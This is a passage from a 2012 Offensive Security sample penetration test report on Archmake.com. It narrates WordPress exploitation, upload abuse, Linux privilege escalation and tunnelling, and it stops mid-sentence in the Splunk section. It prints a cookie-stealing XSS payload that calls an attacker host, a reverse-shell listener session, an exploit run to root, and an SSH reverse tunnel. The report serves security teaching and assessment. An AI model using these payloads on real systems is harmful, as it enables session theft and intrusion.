# 137418089 Penetration Testing Sample Report

> Imported from `/tmp/opencode/htb_archives/oscp/OSCP Writeups/137418089-Penetration-Testing-Sample-Report.pdf`
> Category: `misc`

## Page 1

Penetration	
  Test	
  Report	
  
                                                                        Archmake.com	
  
                                                       Second	
  Edition,	
  28th	
  of	
  February,	
  2012.	
  




Offensive	
  Security	
  Services,	
  LLC	
  
19706	
  One	
  Norman	
  Blvd.	
  
Suite	
  B	
  #253	
  
Cornelius,	
  NC	
  28031	
  
United	
  States	
  of	
  America	
  

Tel:	
       1-­‐402-­‐608-­‐1337	
  
Fax:	
       1-­‐704-­‐625-­‐3787	
  
Email:	
     info@offsec.com	
  
Web:	
       http://www.offensive-­‐security.com

## Page 2

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  


Table	
  of	
  Contents	
  
Executive	
  Summary	
                                                                                                                            1	
  
       Summary	
  of	
  Results	
                                                                                                                 1	
  

Attack	
  Narrative	
                                                                                                                             3	
  
       WordPress	
  Exploitation	
                                                                                                                3	
  
       WordPress	
  Plugin	
  Unintended	
  File	
  Type	
  Upload	
                                                                              6	
  
       Linux	
  Local	
  Privilege	
  Escalation	
                                                                                              8	
  
       Maintaining	
  Access	
  to	
  Compromised	
  Webserver	
                                                                               10	
  
       Vulnerable	
  Splunk	
  Installation	
                                                                                                  11	
  
       Domain	
  Privilege	
  Escalation	
                                                                                                     14	
  
       Database	
  Content	
  Exploitation	
                                                                                                   18	
  
       Attacker	
  Control	
  of	
  Archmake	
  Transactions	
                                                                                 22	
  

Conclusion	
                                                                                                                                   23	
  
       Recommendations	
                                                                                                                       23	
  
       Risk	
  Rating	
                                                                                                                        25	
  

Appendix	
  A:	
  Vulnerability	
  Detail	
  and	
  Mitigation	
                                                                               26	
  
       Risk	
  Rating	
  Scale	
                                                                                                               26	
  
       Unprotected	
  WP-­‐Admin	
  Access	
                                                                                                   26	
  
       Vulnerable	
  WordPress	
  Search	
  Plugin	
                                                                                           26	
  
       Webserver	
  Bzip	
  Vulnerability	
                                                                                                    27	
  
       Vulnerable	
  Splunk	
  Installation	
                                                                                                  27	
  
       Hardcoded	
  Username	
  and	
  Password	
  in	
  Executable	
                                                                          27	
  
       Database	
  Unsalted	
  Password	
  Storage	
                                                                                           28	
  
       Unprotected	
  Database	
  Server	
                                                                                                     28	
  
       Database	
  Contains	
  Unencrypted	
  Credit	
  Card	
  Numbers	
                                                                      28	
  
       Lack	
  of	
  Transaction	
  Verification	
                                                                                             29	
  
       SSH	
  Key	
  Files	
  not	
  Password	
  Protected	
                                                                                   29	
  
       Outbound	
  Access	
  from	
  Webserver	
                                                                                               30	
  
       WordPress	
  Upload	
  Plugin	
  Invalid	
  File	
  Type	
  Checks	
                                                                    30	
  

Appendix	
  B:	
  List	
  of	
  Changes	
  made	
  to	
  Archmake	
  Systems	
                                                                 31	
  

Appendix	
  C:	
  About	
  Offensive	
  Security	
                                                                                             32	
  

	
  

	
  


PTR-­‐20120228	
                          Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
         Page	
  i

## Page 3

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  



Executive	
  Summary	
  
Offensive	
  Security	
  has	
  been	
  contracted	
  to	
  conduct	
  a	
  penetration	
  test	
  against	
  Archmake’s	
  external	
  web	
  
presence.	
   The	
   assessment	
   was	
   conducted	
   in	
   a	
   manner	
   that	
   simulated	
   a	
   malicious	
   actor	
   engaged	
   in	
   a	
  
targeted	
  attack	
  against	
  the	
  company	
  with	
  the	
  goals	
  of:	
  

              o             Identifying	
  if	
  a	
  remote	
  attacker	
  could	
  penetrate	
  Archmake’s	
  defenses.	
  	
  
              o             Determining	
  the	
  impact	
  of	
  a	
  security	
  breach	
  on:	
  
                                          o             The	
  integrity	
  of	
  the	
  company’s	
  order	
  systems.	
  
                                          o             The	
  confidentiality	
  of	
  the	
  company’s	
  customer	
  information.	
  	
  
                                          o             The	
  internal	
  infrastructure	
  and	
  availability	
  of	
  Archmake’s	
  information	
  systems.	
  

The	
  assessment	
  was	
  conducted	
  in	
  accordance	
  with	
  the	
  recommendations	
  outlined	
  in	
  NIST	
  SP	
  800-­‐1151.	
  
The	
  results	
  of	
  this	
  assessment	
  will	
  be	
  used	
  by	
  Archmake	
  to	
  drive	
  future	
  decisions	
  as	
  to	
  the	
  direction	
  of	
  
their	
  information	
  security	
  program.	
  All	
  tests	
  and	
  actions	
  were	
  conducted	
  under	
  controlled	
  conditions.	
  

Summary	
  of	
  Results	
  
Network	
   reconnaissance	
   was	
   conducted	
   against	
   the	
   address	
   space	
   provided	
   by	
   Archmake	
   with	
   the	
  
understanding	
  that	
  this	
  space	
  would	
  be	
  considered	
  the	
  scope	
  for	
  this	
  engagement.	
  It	
  was	
  determined	
  
that	
   the	
   company	
   maintains	
   a	
   minimal	
   external	
   presence,	
   consisting	
   of	
   an	
   external	
   web	
   site	
   and	
   a	
  
hosted	
   mail	
   service.	
   This	
   constituted	
   a	
   small	
   attack	
   surface,	
   necessitating	
   a	
   focus	
   on	
   the	
   primary	
  
website.	
  	
  

While	
   reviewing	
   the	
   security	
   of	
   the	
   primary	
   Archmake	
   website,	
   it	
   was	
   discovered	
   that	
   a	
   vulnerable	
  
WordPress	
  plugin	
  was	
  installed.	
  This	
  plugin	
  was	
  successfully	
  exploited,	
  leading	
  to	
  administrative	
  access	
  
to	
   the	
   WordPress	
   installation.	
   This	
   access	
   was	
   utilized	
   to	
   obtain	
   interactive	
   access	
   to	
   the	
   underlying	
  
operating	
  system,	
  and	
  then	
  escalated	
  to	
  root	
  privileges.	
  

Armed	
   with	
   administrative	
   access	
   to	
   the	
   Archmake	
   webserver,	
   Offensive	
   Security	
   was	
   then	
   able	
   to	
  
identify	
   internal	
   network	
   resources.	
   A	
   vulnerability	
   in	
   an	
   internal	
   system	
   was	
   leveraged	
   to	
   gain	
   local	
  
system	
   access,	
   which	
   was	
   then	
   escalated	
   to	
   domain	
   administrator	
   rights.	
   This	
   placed	
   the	
   entire	
  
infrastructure	
  of	
  the	
  network	
  under	
  the	
  control	
  of	
  the	
  attackers.	
  

	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
   	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  
1
      	
  http://csrc.nist.gov/publications/nistpubs/800-­‐115/SP800-­‐115.pdf	
  


PTR-­‐20120228	
                                                                                 Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                                                            Page	
  1	
  of	
  32

## Page 4

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

While	
   mapping	
   the	
   internal	
   network,	
   an	
   application	
   was	
   discovered	
   that	
   accessed	
   an	
   internal	
   corporate	
  
database.	
  The	
  application	
  was	
  compromised,	
  and	
  in	
  doing	
  so,	
  allowed	
  Offensive	
  Security	
  to	
  gain	
  access	
  
to	
   the	
   internal	
   database	
   where	
   customer	
   information	
   is	
   stored.	
   Additionally,	
   it	
   was	
   found	
   that	
   this	
  
database	
   system	
   manages	
   customer	
   orders.	
   This	
   system	
   was	
   used	
   to	
   process	
   returns	
   on	
   attacker-­‐
controlled	
  credit	
  cards,	
  allowing	
  Offensive	
  Security	
  to	
  extract	
  funds	
  directly	
  from	
  the	
  company.	
  

	
                                                 	
  




PTR-­‐20120228	
                         Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
              Page	
  2	
  of	
  32

## Page 5

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

Attack	
  Narrative	
  

WordPress	
  Exploitation	
  
While	
   conducting	
   discovery	
   against	
   the	
   target	
   systems	
   it	
   was	
   discovered	
   that	
   a	
   WordPress	
   3.3.1	
  
installation	
  was	
  in	
  place.	
  While	
  this	
  system	
  was	
  being	
  reviewed	
  for	
  security	
  issues,	
  the	
  WPScan2	
  tool	
  was	
  
used,	
  which	
  reported	
  that	
  an	
  insecure	
  plugin	
  was	
  in	
  place.	
  	
  

                                     ./wpscan.rb --url www.Archmake.com --enumerate p
                                     ____________________________________________________
                                     __          _______   _____
                                     \ \        / / __ \ / ____|
                                      \ \ /\ / /| |__) | (___     ___ __ _ _ __
                                       \ \/ \/ / | ___/ \___ \ / __|/ _` | '_ \
                                         \ /\ / | |       ____) | (__| (_| | | | |
                                          \/ \/   |_|    |_____/ \___|\__,_|_| |_| v1.1
                                      WordPress Security Scanner by ethicalhack3r.co.uk
                                     Sponsored by the RandomStorm Open Source Initiative
                                     _____________________________________________________
                                     | URL: http://www.Archmake.com/
                                     | Started on Tue Jan 24 18:44:49 2012
                                     [!] The WordPress theme in use is called "twentyeleven".
                                     [!] The WordPress "http://www.Archmake.com/readme.html" file exists.
                                     [!] WordPress version 3.3.1 identified from meta generator.
                                     [+] Enumerating installed plugins...
                                     Checking for 2892 total plugins... 100% complete.
                                     [+] We found 2 plugins:
                                     Name: relevanssi
                                     Location: http://www.Archmake.com/wp-content/plugins/relevanssi/
                                     Directory listing enabled? Yes.
                                     Name: relevanssi
                                     Location: http://www.Archmake.com/wp-content/plugins/relevanssi/
                                     Directory listing enabled? Yes.
                                     [+] There were 1 vulnerabilities identified from the plugin names:
                                     [!] Relevanssi 2.7.2 Wordpress Plugin Stored XSS Vulnerability
                                     * Reference: http://www.exploit-db.com/exploits/16233/
                                     [+] Finished at Tue Jan 24 18:45:30 2012	
  
                                                                                                                                                                                                                                                                                                                 	
  

As	
   reported	
   by	
   WPScan,	
   the	
   Relevanssi	
   plugin	
   suffered	
   from	
   a	
   Cross-­‐Site	
   Scripting	
   Vulnerability3,	
  
documented	
   on	
   the	
   Exploit	
   Database.	
   The	
   aforementioned	
   vulnerability	
   was	
   leveraged	
   to	
   conduct	
   a	
  
Cross-­‐Site	
   Scripting	
   attack,	
   with	
   the	
   intent	
   of	
   stealing	
   authentication	
   cookies	
   from	
   an	
   administrative	
  
user.	
  



	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
   	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  
2
      	
  http://code.google.com/p/wpscan	
  
3
     	
  http://www.exploit-­‐db.com/exploits/16233	
  


PTR-­‐20120228	
                                                                                                                                                                       Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                     Page	
  3	
  of	
  32

## Page 6

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

To	
   conduct	
   this	
   attack,	
   Offensive	
   Security	
   inserted	
   the	
   following	
   code	
   into	
   the	
   search	
   bar	
   on	
   the	
  
Archmake	
  web	
  site:	
  

  <script>new
  Image().src="http://172.16.40.204/p.php?cookie="+document.cookie; </script>
                                                                                                                                                                          	
  




                                                                                                                                       	
  

For	
   this	
   attack	
   to	
   properly	
   execute,	
   a	
   user	
   logged	
   into	
   the	
   WordPress	
   administrative	
   interface	
   was	
  
required	
  to	
  access	
  the	
  “User	
  Searches”	
  page.	
  




                                                                                                                     	
  

When	
   this	
   page	
   was	
   accessed,	
   the	
   cross-­‐site	
   scripting	
   attack	
   was	
   executed.	
   This	
   can	
   be	
   verified	
   by	
  
accessing	
  the	
  view	
  source	
  option	
  on	
  the	
  “User	
  Searches”	
  page.	
  



                                                                                                                                                                          	
  

At	
  the	
  time	
  that	
  the	
  “User	
  Searches”	
  page	
  was	
  accessed,	
  a	
  remote	
  listener	
  was	
  running	
  on	
  the	
  attacker’s	
  
machine.	
  This	
  captured	
  the	
  logged	
  in	
  user’s	
  authentication	
  cookie.	
  




PTR-­‐20120228	
                           Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                 Page	
  4	
  of	
  32

## Page 7

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

  GET
  /p.php?cookie=wordpress_ed8a4e5dd813c7b5d262130b08955a6a=admin%7C1328098588
  %7C72c3335ad1e783b75bb3d8cf9e85fc9c;%20wp-settings-time-
  1=1327925790;%20wordpress_test_cookie=WP+Cookie+check;%20wordpress_logged_i
  n_ed8a4e5dd813c7b5d262130b08955a6a=admin%7C1328098588%7Caf1bcabca49191de76e
  c45e798ae5ada;%20wp-settings-
  1=editor%3Dhtml;%20wordpress_ed8a4e5dd813c7b5d262130b08955a6a=admin%7C13275
  99469%7C3ada64cf8e918c9a4bf148896181fc63;%20wordpress_logged_in_ed8a4e5dd81
  3c7b5d262130b08955a6a=admin HTTP/1.1                                                                                                                                  	
  

This	
   cookie	
   was	
   then	
   manually	
   inserted	
   into	
   Firefox	
   using	
   a	
   cookie	
   editor.	
   This	
   bypassed	
   the	
   login	
  
function	
  by	
  tricking	
  WordPress	
  into	
  believing	
  the	
  attacker	
  had	
  already	
  successfully	
  authenticated	
  to	
  the	
  
system.	
  




                                                                                                                                                        	
  

After	
  reloading	
  the	
  web	
  page,	
  it	
  was	
  verified	
  that	
  administrative	
  access	
  had	
  successfully	
  been	
  obtained.	
  




PTR-­‐20120228	
                          Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                Page	
  5	
  of	
  32

## Page 8

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  




                                                                                                                                                                         	
  

Once	
   this	
   level	
   of	
   administrative	
   access	
   was	
   obtained,	
   full	
   control	
   via	
   the	
   WordPress	
   administrative	
  
interface	
   was	
   possible.	
   This	
   can	
   result	
   in	
   code	
   execution	
   on	
   the	
   site	
   through	
   multiple	
   methods,	
   most	
  
directly	
   through	
   the	
   editing	
   of	
   the	
   WordPress	
   theme	
   files,	
   which	
   grant	
   access	
   to	
   the	
   underlying	
   PHP	
  
code.	
  The	
  integrity	
  of	
  the	
  webserver	
  was	
  now	
  compromised,	
  with	
  multiple	
  escalation	
  paths	
  available	
  to	
  
the	
  attacker.	
  

For	
  details	
  of	
  the	
  exploited	
  vulnerability,	
  please	
  see	
  Appendix	
  A.	
  

WordPress	
  Plugin	
  Unintended	
  File	
  Type	
  Upload	
  
Once	
   administrative	
   access	
   to	
   the	
   WordPress	
   system	
   had	
   been	
   obtained,	
   an	
   effort	
   was	
   taken	
   to	
   identify	
  
any	
  additional	
  vulnerabilities	
  that	
  could	
  be	
  leveraged	
  by	
  an	
  attacker.	
  As	
  part	
  of	
  this	
  effort,	
  a	
  review	
  of	
  
the	
  installed	
  plugins	
  was	
  made.	
  

While	
   conducting	
   this	
   review,	
   a	
   plugin	
   was	
   identified	
   that	
   allowed	
   for	
   the	
   uploading	
   of	
   user	
   supplied	
  
profile	
  images.	
  




                                                                                                                                                            	
  

Upon	
  reviewing	
  the	
  source	
  code	
  for	
  this	
  plugin,	
  Offensive	
  Security	
  discovered	
  that	
  a	
  regular	
  expression	
  
controls	
  the	
  types	
  of	
  files	
  that	
  may	
  be	
  uploaded	
  to	
  the	
  site.	
  



PTR-­‐20120228	
                             Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                Page	
  6	
  of	
  32

## Page 9

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  




                                                                                                                                                                   	
  

The	
  above	
  section	
  of	
  code	
  from	
  the	
  upload	
  script	
  checks	
  for	
  allowed	
  file	
  types	
  in	
  a	
  flawed	
  manner.	
  The	
  
regular	
  expression	
  performs	
  a	
  simple	
  string	
  evaluation,	
  and	
  is	
  the	
  only	
  test	
  used	
  to	
  determine	
  the	
  file	
  
type	
   of	
   the	
   object	
   the	
   user	
   is	
   attempting	
   to	
   upload.	
   The	
   intent	
   of	
   the	
   regex	
   is	
   to	
   match	
   a	
   file	
   name	
   such	
  
as	
   “MyImage.png”,	
   with	
   this	
   highlighted	
   portion	
   of	
   the	
   name	
   equaling	
   the	
   regular	
   expression	
   match.	
  
However,	
   files	
   such	
   as	
   “MyEvilFile.png.php”	
   would	
   successfully	
   match	
   as	
   well,	
   allowing	
   the	
   upload	
   of	
   an	
  
executable	
  script.	
  

It	
  was	
  decided	
  to	
  leverage	
  this	
  vulnerably	
  to	
  upload	
  attacker-­‐supplied	
  tools	
  and	
  scripts	
  to	
  the	
  targeted	
  
system.	
  There	
  are	
  multiple	
  ways	
  that	
  file	
  transfers	
  could	
  be	
  conducted	
  with	
  the	
  level	
  of	
  access	
  that	
  had	
  
been	
   obtained,	
   however,	
   it	
   was	
   decided	
   that	
   leveraging	
   this	
   process	
   had	
   the	
   dual	
   benefit	
   of	
  
demonstrating	
   an	
   existing	
   vulnerability	
   on	
   the	
   site,	
   as	
   well	
   as	
   minimizing	
   the	
   changes	
   made	
   to	
   the	
  
webserver.	
  




                                                                                                                                                                                                 	
  

To	
   verify	
   that	
   the	
   upload	
   process	
   worked	
   as	
   intended,	
   a	
   standard	
   graphic	
   file	
   was	
   uploaded	
   as	
   a	
   test.	
  
Once	
  this	
  was	
  completed	
  successfully,	
  Offensive	
  Security	
  modified	
  the	
  name	
  of	
  a	
  PHP	
  reverse	
  shell	
  (pre-­‐




PTR-­‐20120228	
                                  Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                                    Page	
  7	
  of	
  32

## Page 10

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

configured	
   to	
   connect	
   back	
   to	
   an	
   Offensive	
   Security	
   controlled	
   system	
   so	
   as	
   to	
   not	
   introduce	
   an	
  
additional	
  security	
  vulnerability)	
  and	
  uploaded	
  it	
  to	
  the	
  system.	
  

A	
   listener	
   was	
   then	
   run	
   on	
   the	
   attacker-­‐controlled	
   system	
   and	
   the	
   PHP	
   reverse	
   shell	
   was	
   accessed,	
  
resulting	
   in	
   interactive	
   shell	
   access	
   on	
   the	
   remote	
   system.	
   Because	
   this	
   shell	
   was	
   running	
   within	
   the	
  
context	
  of	
  the	
  webserver,	
  it	
  only	
  had	
  minimal	
  system	
  permissions.	
  

        root@bt:~# nc -lvp 53
        listening on [any] 53 ...
        connect to [172.16.40.204] from www.Archmake.com [172.16.40.1] 34850
        Linux archwww 2.6.32-5-686 #1 SMP Mon Oct 3 04:15:24 UTC 2011 i686
        GNU/Linux
         10:49:14 up 12 days, 23:47, 2 users, load average: 0.00, 0.00, 0.00
        USER      TTY     FROM              LOGIN@   IDLE   JCPU   PCPU WHAT
        rdole     tty7    :0               16Jan12 12days 5:51    0.24s x-session-
        manag
        rdole     pts/2   :0.0             Tue10    6:01m 0.38s 44.68s gnome-
        terminal
        uid=33(www-data) gid=33(www-data) groups=33(www-data)
                                                                                                                                                                                                                                                                                                                          	
  

For	
  details	
  of	
  the	
  exploited	
  vulnerability,	
  please	
  see	
  Appendix	
  A	
  

Linux	
  Local	
  Privilege	
  Escalation	
  
With	
   interactive	
   access	
   to	
   the	
   targeted	
   webserver	
   obtained,	
   the	
   next	
   objective	
   was	
   to	
   gain	
  
administrative	
  access	
  to	
  the	
  system.	
  

The	
   operating	
   system	
   of	
   the	
   webserver	
   was	
   determined	
   to	
   be	
   “Linux version 2.6.32-5-686
(Debian 2.6.32-38) (ben@decadent.org.uk) (gcc version 4.3.5 (Debian 4.3.5-4)
) #1 SMP Mon Oct 3 04:15:24 UTC 2011”.	
   After	
   researching	
   potential	
   attack	
   vectors,	
   it	
   was	
  
discovered	
  that	
  the	
  system	
  was	
  vulnerable	
  to	
  a	
  race	
  condition	
  in	
  bzip2.	
  A	
  publicly	
  available	
  exploit4	
  for	
  
this	
  vulnerability	
  was	
  found	
  on	
  the	
  Exploit	
  Database.	
  

To	
   escalate	
   privileges,	
   the	
   exploit	
   was	
   uploaded	
   to	
   the	
   system	
   via	
   the	
   insecure	
   upload	
   profile	
   picture	
  
plugin.	
  




	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
   	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  
4
      	
  http://www.exploit-­‐db.com/exploits/18147	
  


PTR-­‐20120228	
                                                                                                                                  Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                                                          Page	
  8	
  of	
  32

## Page 11

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  




                                                                                                                                              	
  




                                                                                                                                       	
  

It	
  was	
  then	
  a	
  straightforward	
  process	
  of	
  decompressing	
  the	
  executable,	
  providing	
  execute	
  permissions,	
  
and	
  running	
  the	
  exploit.	
  This	
  resulted	
  in	
  root	
  level	
  access,	
  allowing	
  full	
  control	
  of	
  the	
  entire	
  webserver.	
  


                     $ cd /var/www/wp-content/uploads/2012/02
                     $ ls race.png.gz
                     race.png.gz
                     $ gunzip race.png.gz
                     $ chmod +x race.png
                     $ ./race.png
                     usage: ./race.png <cmd name>
                     $ ./race.png dd
                     id
                     uid=0(root) gid=33(www-data) groups=0(root),33(www-data)
                                                                                                                                                     	
  

At	
   this	
   point,	
   the	
   webserver	
   represents	
   an	
   internal	
   attack	
   platform	
   for	
   a	
   malicious	
   party.	
   With	
   full	
  
administrative	
   access	
   now	
   available,	
   a	
   malicious	
   party	
   could	
   utilize	
   the	
   system	
   for	
   a	
   multitude	
   of	
  
purposes,	
  ranging	
  from	
  attacks	
  against	
  Archmake	
  itself,	
  to	
  attacks	
  against	
  its	
  customers.	
  If	
  this	
  had	
  been	
  
a	
  true	
  compromise,	
  Archmake	
  administrators	
  would	
  not	
  be	
  able	
  to	
  trust	
  any	
  data	
  on	
  the	
  webserver.	
  

For	
  details	
  of	
  the	
  exploited	
  vulnerability,	
  please	
  see	
  Appendix	
  A.	
  




PTR-­‐20120228	
                           Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                          Page	
  9	
  of	
  32

## Page 12

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

Maintaining	
  Access	
  to	
  Compromised	
  Webserver	
  
Once	
   administrative	
   access	
   to	
   the	
   webserver	
   had	
   been	
   established,	
   further	
   attacks	
   against	
   Archmake	
  
required	
  a	
  more	
  stable	
  connection	
  than	
  what	
  was	
  provided	
  by	
  the	
  PHP	
  backdoor.	
  

Upon	
   examining	
   the	
   exploited	
   webserver,	
   it	
   was	
   discovered	
   that	
   an	
   SSH	
   service	
   was	
   running	
   on	
   port	
  
22000.	
  It	
  was	
  decided	
  that	
  using	
  this	
  service	
  was	
  a	
  better	
  solution	
  for	
  establishing	
  a	
  standard	
  method	
  of	
  
interaction	
  without	
  introducing	
  additional	
  security	
  vulnerabilities	
  to	
  the	
  system.	
  

In	
  order	
  to	
  minimize	
  changes	
  to	
  the	
  system,	
  SSH	
  key-­‐based	
  authentication	
  was	
  used	
  for	
  authentication	
  
rather	
   than	
   altering	
   or	
   adding	
   any	
   user	
   accounts.	
   These	
   keys	
   work	
   as	
   a	
   method	
   of	
   authentication	
  
through	
  the	
  use	
  of	
  public	
  key	
  cryptography,	
  consisting	
  of	
  a	
  public/private	
  key	
  pair.	
  To	
  enable	
  this	
  access,	
  
the	
  attacker’s	
  public	
  key	
  was	
  added	
  to	
  the	
  authorized_keys	
  file	
  for	
  the	
  root	
  user.	
  Additionally,	
  the	
  public	
  
key	
  of	
  the	
  web	
  server	
  was	
  copied	
  to	
  the	
  authorized_keys	
  file	
  of	
  the	
  attacking	
  system.	
  

With	
   the	
   aforementioned	
   authentication	
   system	
   in	
   place,	
   a	
   SSH	
   server	
   was	
   started	
   on	
   the	
   attacker's	
  
system	
   on	
   TCP	
   port	
   53.	
   We	
   were	
   confident	
   that	
   the	
   webserver	
   would	
   be	
   able	
   to	
   make	
   outbound	
  
connections	
   to	
   the	
   remote	
   system	
   using	
   that	
   port	
   based	
   upon	
   the	
   initial	
   exploit.	
   From	
   the	
   PHP	
   shell	
  
environment,	
  the	
  command	
  

                     ssh -o 'StrictHostKeyChecking no' -R 22000:127.0.0.1:22000
                     -p 53 172.16.40.204 ping 127.0.0.1
                                                                                                                                                      	
  

was	
   executed	
   and	
   initiated	
   a	
   connection	
   from	
   the	
   victim’s	
   system	
   to	
   the	
   attacker.	
   Additionally,	
   this	
  
created	
   a	
   listener	
   on	
   the	
   attacker's	
   system	
   that	
   would	
   tunnel	
   local	
   connections	
   to	
   the	
   listening	
   SSH	
  
server	
  on	
  the	
  victim's	
  system.	
  




                                                                                                                                               	
  




                                                                                                                                               	
  


PTR-­‐20120228	
                            Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                   Page	
  10	
  of	
  32

## Page 13

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  

This	
   tunnel	
   was	
   then	
   utilized	
   to	
   open	
   a	
   standard	
   SSH	
   connection	
   as	
   the	
   root	
   user	
   to	
   the	
   victim	
   web	
  
server.	
  Additionally,	
  a	
  SOCKS	
  proxy	
  was	
  created	
  between	
  the	
  two	
  systems,	
  allowing	
  applications	
  on	
  the	
  
attacker’s	
   system	
   to	
   access	
   the	
   victim’s	
   network	
   through	
   the	
   proxy.	
   This	
   has	
   the	
   effect	
   of	
   making	
   all	
  
connections	
   appear	
   as	
   if	
   they	
   are	
   coming	
   from	
   the	
   victim’s	
   system.	
   This	
   configuration	
   allowed	
   the	
  
attacker	
  to	
  masquerade	
  as	
  the	
  victim’s	
  system.	
  




                                                                                                                                                                                                                                                                                              	
  

For	
  the	
  purposes	
  of	
  the	
  penetration	
  test,	
  this	
  connection	
  was	
  created	
  manually.	
  In	
  the	
  instance	
  of	
  a	
  true	
  
attack,	
  it	
  is	
  likely	
  that	
  the	
  attacker	
  would	
  implement	
  an	
  automated	
  process	
  to	
  re-­‐create	
  the	
  tunnels	
  if	
  
the	
  connection	
  was	
  broken	
  for	
  any	
  reason.	
  

This	
   phase	
   of	
   the	
   attack	
   did	
   not	
   exploit	
   any	
   vulnerabilities	
   or	
   take	
   advantage	
   of	
   any	
   newly	
   discovered	
  
misconfigurations	
  on	
  the	
  system.	
  It	
  was	
  simply	
  the	
  result	
  of	
  the	
  level	
  of	
  access	
  that	
  had	
  been	
  obtained	
  
on	
   the	
   system	
   due	
   to	
   the	
   success	
   of	
   the	
   previous	
   attacks.	
   This	
   phase	
   is	
   where	
   the	
   attacker	
   consolidated	
  
the	
  necessary	
  access	
  and	
  control,	
  to	
  further	
  penetrate	
  Archmake's	
  network.	
  Clearly	
  understanding	
  this	
  
aspect,	
  is	
  essential	
  in	
  understanding	
  the	
  scope	
  of	
  the	
  penetration.	
  

Vulnerable	
  Splunk	
  Installation	
  	
  
While	
   inspecting	
   the	
   configuration	
   of	
   the	
   compromised	
   webserver,	
   references	
   were	
   discovered	
   to	
   a	
  
10.10.0.x	
   network	
   that	
   appeared	
   to	
   be	
   directly	
   accessible	
   by	
   the	
   compromised	
   system.	
   Network	
  
reconnaissance	
  steps,	
  used	
  to	
  discover	
  additional	
  assets	
  located	
  on	
  this	
  secondary	
  network,	
  revealed	
  a	
  
Splunk	
  server.	
  

Versions	
   of	
   Splunk	
   prior	
   to	
   4.2.5	
   suffer	
   from	
   a	
   remote	
   vulnerability	
   that	
   can	
   be	
   exploited	
   with	
   a	
   publicly	
  
available	
   exploit5	
   located	
   on	
   the	
   Exploit	
   Database.	
   Using	
   the	
   SOCKS	
   proxy	
   that	
   was	
   previously	
  
established,	
   Offensive	
   Security	
   accessed	
   the	
   web	
   interface	
   of	
   the	
   Splunk	
   installation,	
   and	
   identified	
   that	
  
the	
  installed	
  version	
  was	
  4.2.2,	
  and	
  thus,	
  vulnerable	
  to	
  attack.	
  



	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
   	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  	
  
5
      	
  http://www.exploit-­‐db.com/exploits/18245	
  


PTR-­‐20120228	
                                                                                                                                  Copyright	
  ©	
  2012	
  Offensive	
  Security	
  Ltd.	
  All	
  rights	
  reserved.	
                                                            Page	
  11	
  of	
  32

## Page 14

PENETRATION	
  TEST	
  REPORT	
  –	
  ARCHMAKE.COM	
  




                                                                                                                                                               	
  

To	
  conduct	
  the	
  attack,	
  the	
  public	
  exploit	
  was	
  transferred	
  to	
  the	
  compromised	
  webserver,	
  and	
  then	
  run	
  
against	
  the	
  targeted	
  system.	
  This	
  attack	
  is	
  conducted	
  in	
  a	
  blind	
  manner,	
  resulting	
  in	
  no	
  response	
  back	
  
from	
  the	
  executed	
  commands.	
  Because	
  the	
  remote	
  system	
  was	
  Windows-­‐based,	
  it	
  was	
  decided	
  that	
  an	
  
attempt	
  would	
  be	
  made	
  to	
  create	
  a	
  user	
  account	
  on	
  the	
  remote	
  system.	
  As	
  Splunk	
  is	
  often	
  installed	
  with	
  
local	
  SYSTEM	
  privileges,	
  this	
  user	
  would	
  then	
  be	
